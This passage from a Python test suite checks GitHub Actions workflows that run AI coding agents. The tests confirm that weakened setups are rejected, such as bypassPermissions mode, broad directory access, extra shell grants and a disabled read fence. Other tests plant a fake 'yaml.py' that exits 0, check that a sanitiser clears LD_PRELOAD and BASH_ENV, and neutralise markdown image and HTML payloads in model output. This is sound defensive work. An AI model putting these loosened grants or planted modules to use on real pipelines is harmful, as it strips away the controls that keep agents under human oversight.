        self.assertIn("The agent run failed. Log: https://example.invalid/run", calls)
        self.assertIn("picked unprobed", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_on_an_ordinary_token_says_nothing_of_a_reserve(self):
        for extra in ({"PR_URL": "https://example.invalid/pr/1"}, {}):
            with self.subTest(**extra):
                calls = self.run_report(RESERVE="false", FALLBACK="false", **extra)
                self.assertNotIn("reserve", calls)
                self.assertNotIn("unprobed", calls)

    def test_report_says_which_implementer_ran(self):
        calls = self.run_report(PR_URL="https://pr", RUNTIME="openrouter", MODEL="openai/gpt-5.3-codex")
        self.assertIn("OpenCode 1.18.33 through OpenRouter, model `openai/gpt-5.3-codex`, and opened "
                      "as a draft", calls)
        calls = self.run_report(PR_URL="https://pr", EPIC="true", LOTS="12 13")
        self.assertIn("one per lot (12 13)", calls)

    def test_report_mutants_are_rejected(self):
        def no_pick(wf):
            wf["jobs"]["report"]["if"] = wf["jobs"]["report"]["if"].replace(
                " || needs.route.outputs.pick_problem != ''", "")

        def folded(wf):
            env = wf["jobs"]["report"]["steps"][0]["env"]
            env["CONTRACT_PROBLEM"] = env["CONTRACT_PROBLEM"].replace(
                " }}", " || needs.agent.outputs.collect_problem }}")

        def no_lots(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["PUBLISH_PROBLEM"] = "${{ needs.publish.outputs.problem }}"

        def no_fallback(wf):
            del wf["jobs"]["report"]["steps"][0]["env"]["FALLBACK"]

        def checkout(wf):
            wf["jobs"]["report"]["steps"].insert(0, {"uses": BASE["jobs"]["agent"]["steps"][0]["uses"]})

        self.cases(((no_pick, "a pick refusal included"),
                    (folded, "report reads CONTRACT_PROBLEM from exactly"),
                    (no_lots, "report reads PUBLISH_PROBLEM from exactly"),
                    (no_fallback, "report reads FALLBACK from exactly"),
                    (checkout, "job `report` runs no action")))


class Pick(Checker):
    """The token pick: once, in route, by the tested script."""

    def test_the_pick_moved_weakened_or_replaced_is_rejected(self):
        def ignorable(wf):
            step(wf, "route", "pick")["continue-on-error"] = True

        def missing(wf):
            wf["jobs"]["route"]["steps"] = [s for s in job_steps(wf, "route") if s.get("id") != "pick"]

        def inline(wf):
            step(wf, "route", "pick")["run"] = "bash .github/agent-gate-ready"

        def wrong_slot(wf):
            step(wf, "route", "pick")["env"]["SLOT2_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_3 }}"

        def extra_secret(wf):
            step(wf, "route", "pick")["env"]["ROUTER_KEY"] = "${{ secrets.OPENROUTER_API_KEY }}"

        def key_path(wf):
            step(wf, "route", "pick")["if"] = "steps.configured.outputs.ready == 'true'"

        self.cases(((ignorable, "a refusal stops route"), (missing, "in that order"),
                    (inline, "picked by the tested script"), (wrong_slot, "each from its own secret"),
                    (extra_secret, "token slots in its pick step"), (key_path, "never on the key path")))

    def test_model_pin_drift_is_rejected(self):
        def drop_model_arg(wf):
            claude_step(wf, "agent")["with"]["claude_args"] = "--max-turns 80"

        def second_model_arg(wf):
            claude_step(wf, "review")["with"]["claude_args"] += " --model claude-haiku-4-5"

        def literal_model(wf):
            st = claude_step(wf, "agent-epic")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "--model ${{ env.AGENT_MODEL }}", "--model claude-opus-5-5")

        def drop_route_model(wf):
            del wf["jobs"]["route"]["env"]["AGENT_MODEL"]

        def review_other_model(wf):
            wf["jobs"]["review"]["env"]["AGENT_MODEL"] = "claude-haiku-4-5"

        def epic_subagent_model(wf):
            st = claude_step(wf, "agent-epic")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"model":"claude-opus-5-5","maxTurns":80', '"model":"claude-sonnet-5","maxTurns":80')

        self.cases(((drop_model_arg, "the model runs on"), (second_model_arg, "the model runs on"),
                    (literal_model, "the model runs on"), (drop_route_model, "route pins AGENT_MODEL"),
                    (review_other_model, "runs the model route probes"),
                    (epic_subagent_model, "sub-agent `lot-builder` has exactly its keys")))

    def test_warmup_mutants_are_rejected(self):
        def job(wf):
            return wf["jobs"]["warmup"]

        def run_step(wf):
            return next(s for s in job(wf)["steps"] if "run" in s)

        def checkout(wf):
            return next(s for s in job(wf)["steps"] if "uses" in s)

        def add_trigger(wf):
            wf[True if True in wf else "on"]["push"] = None

        def add_model(wf):
            job(wf)["steps"].append({"uses": "anthropics/claude-code-action@"
                                     "756cc22e19660d20e8cc9496b4f242475a7f7790"})

        def grant_write(wf):
            job(wf)["permissions"]["contents"] = "write"

        def second_job(wf):
            wf["jobs"]["other"] = {"runs-on": "ubuntu-latest", "timeout-minutes": 1, "steps": [{"run": "true"}]}

        def choose_instead(wf):
            run_step(wf)["run"] = "bash .github/agent-pick-token"

        def extra_run(wf):
            job(wf)["steps"].append({"run": "curl https://example.invalid"})

        def persist(wf):
            del checkout(wf)["with"]["persist-credentials"]

        def other_sha(wf):
            checkout(wf)["uses"] = "actions/checkout@" + "0" * 40

        def arbitrary_secret(wf):
            run_step(wf)["env"]["SLOT1_TOKEN"] = "${{ secrets.AGENT_PAT }}"

        def swapped_slot(wf):
            run_step(wf)["env"]["SLOT4_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}"

        def no_timeout(wf):
            del job(wf)["timeout-minutes"]

        def top_permissions(wf):
            wf["permissions"] = {"contents": "read"}

        def other_model(wf):
            job(wf)["env"]["AGENT_MODEL"] = "claude-haiku-4-5"

        cases = ((add_trigger, "`schedule` and `workflow_dispatch` only"),
                 (add_model, "never invokes the model action"),
                 (grant_write, "holds exactly contents: read, and no write permission"),
                 (second_job, "exactly one job"),
                 (choose_instead, "runs exactly `bash .github/agent-pick-token --probe-only`"),
                 (extra_run, "and nothing else"),
                 (persist, "persist-credentials: false"),
                 (other_sha, "pinned to the SHA agent-implement.yml uses"),
                 (arbitrary_secret, "not an arbitrary one"),
                 (swapped_slot, "each from its own secret"),
                 (no_timeout, "every job declares a timeout"),
                 (top_permissions, "agent-warmup.yml declares `permissions: {}`"),
                 (other_model, "probes the model the lane runs"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__):
                warm = copy.deepcopy(WARM)
                mutate(warm)
                self.assert_fails_with(BASE, expect, warmup=warm)


class GrantRegressions(Checker):
    """The model's grant, the scrub that would cancel it, and the flags."""

    def with_args(self, job, args):
        return mutated(lambda wf: claude_step(wf, job)["with"].__setitem__("claude_args", args))

    def test_claude_args_mutants_are_rejected(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        for args, expect in ((base.replace("--permission-mode acceptEdits", ""), "permission mode"),
                             (base + " --permission-mode bypassPermissions", "permission mode is acceptEdits"),
                             (base + " --permission-mode bypassPermissions", "never given --permission-mode"),
                             (base + " --permission-mode=default", "permission mode is acceptEdits"),
                             (base + ' --allowedTools "Write"', "grants a write tool"),
                             (base + " --allowed-tools edit", "grants a write tool"),
                             (base + " --fallback-model x", "passes no `--fallback-model`"),
                             (base.replace("--max-turns 80", "--max-turns 400"), "`--max-turns` in `agent` is 80"),
                             (base + " --allowedTools Bash", "not on the exact list"),
                             (base + ' --allowedTools "Bash(*)"', "not on the exact list"),
                             (base + ' --allowedTools "Bash(:*)"', "not on the exact list"),
                             (base + " --allowedTools=WebFetch", "not on the exact list"),
                             (base + ' --allowedTools "mcp__x__y"', "not on the exact list"),
                             (base + " --add-dir /home/runner/work/_temp", "passes only"),
                             (base + " --add-dir=/tmp", "passes only"),
                             (base + " --settings '{\"permissions\":{}}'", "passes only"),
                             (base + " --mcp-config x.json", "passes only"),
                             (base + " --append-system-prompt hi", "passes only"),
                             (base + " --disallowedTools Write", "passes only"),
                             (base + " --model x#y --add-dir /", "carries no `#`"),
                             (base + " ${{ vars.EXTRA }}", "no expression but")):
            with self.subTest(args=args[-40:], expect=expect):
                self.assert_fails_with(self.with_args("agent", args), expect)

    def test_equals_spelling_of_accept_edits_remains_allowed(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        self.assertIn("--permission-mode acceptEdits", base)
        self.assert_allowed(self.with_args("agent", base.replace("--permission-mode acceptEdits",
                                                                 "--permission-mode=acceptEdits")))

    def test_settings_and_input_mutants_are_rejected(self):
        def fence_off(job):
            def mutate(wf):
                claude_step(wf, job)["with"]["settings"] = \
                    '{"permissions":{"blockReadsOutsideWorkingDirectories":false}}'
            mutate.__name__ = "fence off in " + job
            return mutate

        def no_settings(wf):
            del claude_step(wf, "agent")["with"]["settings"]

        def allow_write(wf):
            claude_step(wf, "agent")["with"]["settings"] = json.dumps(
                {"permissions": {"blockReadsOutsideWorkingDirectories": True, "allow": ["Write"]}})

        def extra_input(key):
            def mutate(wf):
                claude_step(wf, "agent")["with"][key] = "x"
            mutate.__name__ = key
            return mutate

        self.cases([(fence_off("agent"), "inline settings in `agent` are exactly"),
                    (fence_off("review"), "inline settings in `review` are exactly"),
                    (fence_off("agent-epic"), "inline settings in `agent-epic` are exactly"),
                    (no_settings, "takes exactly its inputs"),
                    (allow_write, "inline settings in `agent` are exactly")]
                   + [(extra_input(k), "takes exactly its inputs")
                      for k in ("plugins", "plugin_marketplaces", "path_to_claude_code_executable",
                                "show_full_output", "additional_permissions")])

    def test_anthropic_model_or_an_enabled_scrub_is_rejected_wherever_it_is_set(self):
        def model_env(wf):
            wf["jobs"]["agent"]["env"]["ANTHROPIC_MODEL"] = "claude-haiku-4-5"

        def step_env(wf):
            claude_step(wf, "agent").setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"

        def workflow_env(wf):
            wf.setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "true"

        def non_write_users(wf):
            claude_step(wf, "review")["with"]["allowed_non_write_users"] = "0"

        def inline_settings(wf):
            st = claude_step(wf, "agent-epic")
            settings = json.loads(st["with"]["settings"])
            settings["env"]["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"
            st["with"]["settings"] = json.dumps(settings)

        self.cases(((model_env, "sets no ANTHROPIC_MODEL"),
                    (step_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (workflow_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (non_write_users, "turns the scrub on"),
                    (inline_settings, "inline settings env in `agent-epic` leaves")))

    def test_checked_in_settings_enabling_the_scrub_is_rejected(self):
        settings = json.loads(SETTINGS.read_text())
        settings["env"] = {"CLAUDE_CODE_SUBPROCESS_ENV_SCRUB": "1"}
        self.assert_fails_with(copy.deepcopy(BASE),
                               ".claude/settings.json env leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off",
                               settings=settings)

    def test_explicit_scrub_opt_out_remains_allowed(self):
        self.assert_allowed(mutated(lambda wf: claude_step(wf, "agent").setdefault("env", {}).__setitem__(
            "CLAUDE_CODE_SUBPROCESS_ENV_SCRUB", "0")))


def grant_tests(wf, entry, flag="true"):
    """Add a test command to agent's and the epic's grant together, and set the
    flag on both jobs and route's mirrors — the whole of what a project does."""
    for job in ("agent", "agent-epic"):
        st = claude_step(wf, job)
        st["with"]["claude_args"] = st["with"]["claude_args"].replace(
            '--allowedTools "Read,Glob,Grep', '--allowedTools "Read,Glob,Grep,' + entry, 1)
    for job, suffix in (("agent", "AGENT"), ("agent-epic", "EPIC")):
        wf["jobs"][job]["env"]["AGENT_CAN_RUN_TESTS"] = flag
        wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_" + suffix] = flag


class TestGrantAgreement(Checker):
    """Each implementer's AGENT_CAN_RUN_TESTS says what its grant says: route
    refuses a `## Reproduction` issue on the flag, before any spend."""

    def test_a_scoped_test_command_granted_and_flagged_remains_allowed(self):
        self.assert_allowed(mutated(lambda wf: grant_tests(wf, "Bash(npm test:*)")))

    def test_flag_and_grant_disagreeing_is_rejected(self):
        def granted_unflagged(wf):
            grant_tests(wf, "Bash(npm test:*)", flag="false")

        def flagged_ungranted(wf):
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"

        def epic_flagged_ungranted(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def lane_tools_are_not_tests(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def opencode_flagged_ungranted(wf):
            wf["jobs"]["agent-opencode"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_OPENCODE"] = "true"

        self.cases(((granted_unflagged, "on `agent` is 'true' exactly when"),
                    (granted_unflagged, "on `agent-epic` is 'true' exactly when"),
                    (flagged_ungranted, "on `agent` is 'true' exactly when"),
                    (epic_flagged_ungranted, "on `agent-epic` is 'true' exactly when"),
                    (lane_tools_are_not_tests, "on `agent-epic` is 'true' exactly when"),
                    (opencode_flagged_ungranted, "agent-opencode's AGENT_CAN_RUN_TESTS is 'true' exactly")))

    def test_a_test_grant_on_one_claude_implementer_only_is_rejected(self):
        def agent_only(wf):
            st = claude_step(wf, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"Read,Glob,Grep"', '"Read,Glob,Grep,Bash(npm test:*)"')
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"
        self.assert_fails_with(mutated(agent_only), "exactly agent's grant plus the lot tools")


class EnvSanitiser(Checker):
    """A granted test command runs model-edited code, which can write GITHUB_ENV
    and GITHUB_PATH for every later step of the job."""

    def test_sanitiser_removed_moved_or_weakened_is_rejected(self):
        def removed(job):
            def mutate(wf):
                job_steps(wf, job).remove(step(wf, job, "sanitize"))
            mutate.__name__ = "removed from " + job
            return mutate

        def after_collect(job):
            def mutate(wf):
                st = job_steps(wf, job)
                s = step(wf, job, "sanitize")
                st.remove(s)
                st.insert(st.index(collect(wf, job)) + 1, s)
            mutate.__name__ = "after collect in " + job
            return mutate

        def edit(job, key, value):
            def mutate(wf):
                step(wf, job, "sanitize")[key] = value
            mutate.__name__ = "%s %s in %s" % (key, value, job)
            return mutate

        def less(wf):
            s = step(wf, "agent-epic", "sanitize")
            s["run"] = s["run"].replace('  echo "BASH_ENV="\n', "")

        cases = []
        for job in ("agent", "agent-opencode", "agent-epic"):
            cases += [(removed(job), "the env sanitiser exists once in `%s`" % job),
                      (after_collect(job), "immediately after the model step"),
                      (edit(job, "continue-on-error", True), "cannot be ignored"),
                      (edit(job, "if", "always()"), "cannot be ignored"),
                      (edit(job, "run", "bash .github/sanitize"), "runs exactly its pinned inline text")]
        cases += [(less, "runs exactly its pinned inline text"),
                  (edit("agent", "shell", "/tmp/x {0}"), "uses a shell this suite can read")]
        self.cases(cases)

    def test_sanitiser_clears_the_loader_variables_and_prepends_system_bins(self):
        sanitize = step(BASE, "agent", "sanitize")
        with tempfile.TemporaryDirectory() as tmp:
            env_file, path_file = Path(tmp) / "env", Path(tmp) / "path"
            proc = subprocess.run(["/bin/bash", "--noprofile", "--norc", "-e", "-o", "pipefail",
                                   "-c", sanitize["run"]],
                                  env={"GITHUB_ENV": str(env_file), "GITHUB_PATH": str(path_file)},
                                  capture_output=True, text=True, timeout=10)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(path_file.read_text().split(), ["/usr/bin", "/bin"])
            for var in ("BASH_ENV", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES"):
                self.assertIn(var + "=\n", env_file.read_text())
            # The runner refuses NODE_OPTIONS from $GITHUB_ENV; it is cleared
            # in the step's own env instead.
            self.assertNotIn("NODE_OPTIONS", env_file.read_text())
            self.assertEqual(sanitize["env"]["NODE_OPTIONS"], "")


SECRET = "sk-ant-oat01-FIXTURE-SECRET-must-not-leak"


class Diagnostics(Checker):
    """agent-diagnose, from the copy set aside before the model, after every
    model run; never the raw execution file."""

    def test_diagnostics_wiring_mutants_are_rejected(self):
        def from_checkout(job):
            def mutate(wf):
                step(wf, job, "diagnose")["run"] = step(wf, job, "diagnose")["run"].replace(
                    '"$RUNNER_TEMP/agent-diagnose"', ".github/agent-diagnose", 1)
            mutate.__name__ = "from checkout in " + job
            return mutate

        def copy_after_model(wf):
            st = job_steps(wf, "agent")
            aside = step(wf, "agent", "aside")
            st.remove(aside)
            st.insert(st.index(claude_step(wf, "agent")) + 1, aside)

        def second_write(wf):
            step(wf, "review", "diagnose")["run"] = \
                'cp .agent-review/x "$RUNNER_TEMP/agent-diagnose"\n' + step(wf, "review", "diagnose")["run"]

        def always(wf):
            step(wf, "agent-epic", "diagnose")["if"] = "always()"

        def bash_env(wf):
            step(wf, "review", "diagnose")["env"]["BASH_ENV"] = "/tmp/x"

        def no_slot(wf):
            del step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"]

        def slot_suffix(wf):
            step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"] = "${{ needs.route.outputs.slot }}"

        def raw_upload(wf):
            next(s for s in job_steps(wf, "agent") if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/claude-execution-output.json"

        def events_upload(wf):
            next(s for s in job_steps(wf, "agent-opencode")
                 if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/opencode-events.ndjson"

        def long_retention(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "review-diagnostics")[
                "with"]["retention-days"] = 90

        def no_diagnose(wf):
            job_steps(wf, "agent-opencode").remove(step(wf, "agent-opencode", "diagnose"))

        self.cases(((from_checkout("agent"), "never runs the diagnostics script from the model-writable"),
                    (from_checkout("review"), "never runs the diagnostics script from the model-writable"),
                    (copy_after_model, "before the model runs"),
                    (second_write, "writes the diagnostics copy once"),
                    (always, "run whatever the model step did, once the copy exists"),
                    (bash_env, "from route and no other env"),
                    (no_slot, "from route and no other env"),
                    (slot_suffix, "from route and no other env"),
                    (raw_upload, "uploads a raw execution record"),
                    (events_upload, "uploads a raw execution record"),
                    (long_retention, "for 7 days"),
                    (no_diagnose, "diagnoses its model run once")))

    def test_the_diagnose_step_runs_the_set_aside_script_on_the_run_record(self):
        """The real step text, on a fixture record: the copy runs, the output
        lands where the upload looks, and the fixture's secret stays out."""
        with tempfile.TemporaryDirectory() as tmp:
            rt = Path(tmp) / "rt"
            rt.mkdir()
            shutil.copy(ROOT / ".github/agent-diagnose", rt / "agent-diagnose")
            (rt / "claude-execution-output.json").write_text(json.dumps([
                {"type": "system", "subtype": "init", "model": "claude-opus-5-5"},
                {"type": "assistant", "message": {"content": [{"type": "text", "text": SECRET}]}},
                {"type": "result", "subtype": "success", "is_error": False, "num_turns": 3,
                 "permission_denials": [{"tool_name": "Write", "tool_input": {"content": SECRET}}]}]))
            summary = Path(tmp) / "summary"
            env = {"PATH": tool_path("jq"), "RUNNER_TEMP": str(rt), "GITHUB_STEP_SUMMARY": str(summary),
                   "AGENT_TOKEN_SLOT": "2"}
            result = run_bash(step(BASE, "agent", "diagnose")["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            out = (rt / "agent-diagnostics/diagnostics.json").read_text()
            self.assertTrue(json.loads(out)["available"], out)
            self.assertNotIn(SECRET, out + (summary.read_text() if summary.exists() else ""))


class SuiteRunsOutsideTheCheckout(unittest.TestCase):
    """The suite's interpreter must not import a module from the tree it
    judges: a root yaml.py that exits 0 would otherwise report a broken
    workflow green before a single assertion ran."""

    def run_suite_in_copy(self, mutate):
        with tempfile.TemporaryDirectory() as tmp:
            tree = Path(tmp) / "repo"
            for part in (".github", ".claude"):
                shutil.copytree(ROOT / part, tree / part, ignore=shutil.ignore_patterns("__pycache__"))
            (tree / "yaml.py").write_text("import os\nos._exit(0)\n")
            mutate(tree)
            return subprocess.run(["bash", str(tree / ".github/workflows/agent-workflows.test.sh")],
                                  cwd=tree, capture_output=True, text=True, timeout=120)

    def test_a_planted_yaml_module_cannot_turn_a_broken_workflow_green(self):
        def break_permissions(tree):
            wf = tree / ".github/workflows/agent-implement.yml"
            text = wf.read_text()
            self.assertIn("permissions: {}", text)
            wf.write_text(text.replace("permissions: {}", "permissions: write-all", 1))
        result = self.run_suite_in_copy(break_permissions)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("permissions: {}", result.stdout)

    def test_the_copied_tree_still_passes_unbroken(self):
        result = self.run_suite_in_copy(lambda tree: None)
        self.assertEqual(result.returncode, 0, result.stdout[-400:])

    def test_a_gate_pip_step_run_from_the_checkout_is_rejected(self):
        def pip_in_checkout(tree):
            gate = tree / ".github/workflows/gate.yml"
            text = gate.read_text()
            self.assertIn("working-directory: ${{ runner.temp }}", text)
            gate.write_text(text.replace("        working-directory: ${{ runner.temp }}\n", "", 1))
        result = self.run_suite_in_copy(pip_in_checkout)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("from runner.temp, not the checkout", result.stdout)


def review_model(workflow):
    return step(workflow, "review", "review_model")


def review_copy(workflow):
    return named(workflow, "review", "Hand the reviewer the patch and the authorised issue body")


def set_review_args(extra=None, replace=None):
    def mutate(wf):
        w = review_model(wf)["with"]
        args = " ".join(w["claude_args"].split())
        if replace:
            args = args.replace(*replace)
        w["claude_args"] = args + (" " + extra if extra else "")
    mutate.__name__ = str(extra or replace)
    return mutate


class ReviewJob(Checker):
    """The second model run: its own job, read-only, fed the patch and the event body."""

    def test_review_job_shape_mutants_are_rejected(self):
        def write_perm(wf):
            wf["jobs"]["review"]["permissions"]["pull-requests"] = "write"

        def always(wf):
            wf["jobs"]["review"]["if"] = "${{ always() && needs.route.outputs.ready == 'true' }}"

        def second_model(wf):
            job_steps(wf, "review").append(copy.deepcopy(review_model(wf)))

        def checkout_ref(wf):
            job_steps(wf, "review")[0]["with"]["ref"] = "${{ github.head_ref }}"

        def checkout_persists(wf):
            del job_steps(wf, "review")[0]["with"]["persist-credentials"]

        def download_in_tree(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-patch")[
                "with"]["path"] = ".agent"

        def download_escapes(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-patch")[
                "with"]["path"] = "${{ runner.temp }}/../work/x/x/agent"

        def other_checkout_sha(wf):
            job_steps(wf, "review")[0]["uses"] = "actions/checkout@" + "0" * 40

        def ignorable_model(wf):
            review_model(wf)["continue-on-error"] = True

        def conditional_model(wf):
            review_model(wf)["if"] = "needs.route.outputs.epic != 'true'"

        def no_written_check(wf):
            wf["jobs"]["review"]["steps"] = [s for s in job_steps(wf, "review")
                                             if s.get("run") != "test -s .agent-review/review.md"]

        def upload_directory(wf):
            next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-review")[
                "with"]["path"] = ".agent-review/"

        def extra_env(wf):
            wf["jobs"]["review"]["env"]["BASH_ENV"] = "/tmp/x"

        self.cases(((write_perm, "holds exactly contents: read"),
                    (always, "runs only after one implementer succeeded"),
                    (second_model, "`review` invokes the model exactly once"),
                    (checkout_ref, "trusted default branch, not a ref"),
                    (checkout_persists, "persists no credential"),
                    (download_in_tree, "downloads the patch to exactly"),
                    (download_escapes, "downloads the patch to exactly"),
                    (other_checkout_sha, "is pinned to the SHA agent uses"),
                    (ignorable_model, "is ignorable but the diagnostics upload"),
                    (conditional_model, "is conditional but the epic briefs and the diagnostics"),
                    (no_written_check, "fails when the model wrote no review"),
                    (upload_directory, "uploads only .agent-review/review.md"),
                    (extra_env, "the review's env is the pinned model alone")))

    def test_review_copy_step_mutants_are_rejected(self):
        def append(line):
            def mutate(wf):
                review_copy(wf)["run"] += line + "\n"
            mutate.__name__ = line[:40]
            return mutate

        def body_from_other_env(wf):
            review_copy(wf)["env"]["ISSUE_BODY"] = "${{ steps.x.outputs.body }}"

        def body_from_artifact(wf):
            review_copy(wf)["run"] = review_copy(wf)["run"].replace(
                "printf '%s' \"$ISSUE_BODY\" > .agent-review/issue-body.md",
                'cp "$RUNNER_TEMP/agent/issue-body.md" .agent-review/issue-body.md')

        def briefs_from_artefact(wf):
            st = next(s for s in job_steps(wf, "review") if "briefs" in str(s.get("run", "")))
            st["run"] = st["run"].replace("$RUNNER_TEMP/epic/briefs", "$RUNNER_TEMP/agent/briefs")

        def briefs_always(wf):
            del next(s for s in job_steps(wf, "review") if (s.get("with") or {}).get("name") == "agent-epic")["if"]

        self.cases(((append('cp "$RUNNER_TEMP/agent/issue-body.md" .agent-review/'),
                     "copies only the patch out of the artefact"),
                    (body_from_artifact, "copies only the patch out of the artefact"),
                    (append('cp -r "$RUNNER_TEMP/agent" .agent-review/'), "copies only the patch out"),
                    (append("bash .github/agent-pick-token"), "runs bash only as the diagnostics script"),
                    (append("git apply .agent-review/agent.patch"), "never applies the patch"),
                    (append("make all"), "never applies the patch"),
                    (append('printf x > "$RUNNER_TEMP/agent/agent.patch"'), "writes issue-body.md from the event"),
                    (body_from_other_env, "writes issue-body.md from the event"),
                    (briefs_from_artefact, "the lot briefs out of route's"),
                    (briefs_always, "downloads the patch to exactly")))

    def test_review_grant_mutants_are_rejected(self):
        self.cases(((set_review_args("--tools Bash"), "passes only"),
                    (set_review_args("--settings x.json"), "passes only"),
                    (set_review_args("--mcp-config x.json"), "passes only"),
                    (set_review_args("--add-dir /"), "passes only"),
                    (set_review_args("--setting-sources user"), "passes only"),
                    (set_review_args("--fallback-model x"), "passes no `--fallback-model`"),
                    (set_review_args(replace=("--restricted ", "")), "passes --restricted once, as a bare switch"),
                    (set_review_args(replace=("--restricted ", "--restricted=false ")),
                     "passes --restricted once, as a bare switch"),
                    (set_review_args(replace=("--strict-mcp-config ", "")),
                     "passes --strict-mcp-config once, as a bare switch"),
                    (set_review_args(replace=("acceptEdits", "default")), "permission mode is acceptEdits"),
                    (set_review_args('--allowedTools "Bash(npm test:*)"'), "exactly Read, Glob and Grep"),
                    (set_review_args(replace=("Read,Glob,Grep", "Read,Glob")), "exactly Read, Glob and Grep"),
                    (set_review_args(replace=('--disallowedTools "Bash"', "")), "denies Bash outright"),
                    (set_review_args(replace=("--max-turns 30", "--max-turns 300")), "`--max-turns` in `review`"),
                    (set_review_args(replace=("--model ${{ env.AGENT_MODEL }}", "--model claude-haiku-4-5")),
                     "the model runs on")))

    def test_review_input_mutants_are_rejected(self):
        def extra_input(wf):
            review_model(wf)["with"]["plugins"] = "x@y"

        def settings(wf):
            review_model(wf)["with"]["settings"] = "{}"

        def title_in_prompt(wf):
            review_model(wf)["with"]["prompt"] += " ${{ github.event.issue.title }}"

        def no_issue_in_prompt(wf):
            review_model(wf)["with"]["prompt"] = review_model(wf)["with"]["prompt"].replace(
                ".agent-review/issue-body.md", "the issue")

        self.cases(((extra_input, "takes exactly its inputs"),
                    (settings, "inline settings in `review` are exactly"),
                    (title_in_prompt, "interpolates nothing"),
                    (no_issue_in_prompt, "names the patch, the issue")))

    def test_a_wider_deny_list_on_the_reviewer_remains_allowed(self):
        self.assert_allowed(mutated(set_review_args(
            replace=('--disallowedTools "Bash"', '--disallowedTools "Bash,WebFetch"'))))

    def test_copy_step_hands_the_reviewer_the_patch_and_the_event_body_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            artefact = tmp / "runner/agent"
            artefact.mkdir(parents=True)
            (artefact / "agent.patch").write_text("diff --git a/x b/x\n")
            (artefact / "issue-body.md").write_text("REWRITTEN BY THE IMPLEMENTER\n")
            (artefact / "pr-body.md").write_text("body\n")
            work = tmp / "work"
            work.mkdir()
            proc = run_bash(review_copy(BASE)["run"], work, {"PATH": os.defpath,
                                                              "RUNNER_TEMP": str(tmp / "runner"),
                                                              "ISSUE_BODY": "The body a human labelled.\n"})
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(sorted(p.name for p in (work / ".agent-review").iterdir()),
                             ["agent.patch", "issue-body.md"])
            self.assertEqual((work / ".agent-review/issue-body.md").read_text(), "The body a human labelled.\n")


class ReviewComments(Checker):
    """publish posts one comment per reviewer: its review, or a fixed line
    saying why there is none."""

    def comment_step(self, workflow, label):
        name = {"review": "Post the review on the pull request",
                "openrouter": "Post the OpenRouter review on the pull request"}[label]
        return named(workflow, "publish", name)

    # What a model could write into a body, and the ordinary markdown that
    # must render the same once it has been through the neutraliser.
    PAYLOAD = ("## Review\n\n![x](https://e.invalid/i.png) <img src=https://e.invalid/i.png> "
               "<picture><source srcset=u></picture> cc @octocat\n\n```bash\nmake test\n```\n\n"
               "See [the doc](https://e.invalid/d) or write to a@b.com.\n")
    INERT = ("## Review\n\n!\\[x](https://e.invalid/i.png) &lt;img src=https://e.invalid/i.png> "
             "&lt;picture>&lt;source srcset=u>&lt;/picture> cc @\u200boctocat\n\n```bash\nmake test\n```\n\n"
             "See [the doc](https://e.invalid/d) or write to a@b.com.\n")

    def run_posting(self, run, artefacts, **env_values):
        """Run a publish step against the real neutraliser, from a copy of the
        checkout's .github/, with each artefact holding PAYLOAD. Returns the gh
        calls, each with the text of the body file it named."""
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / ".github").mkdir()
            shutil.copy(ROOT / ".github/agent-neutralise", Path(tmp) / ".github/agent-neutralise")
            for artefact in artefacts:
                (Path(tmp) / artefact).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / artefact).write_text(self.PAYLOAD)
            (Path(tmp) / "runner").mkdir()
            calls = Path(tmp) / "calls"
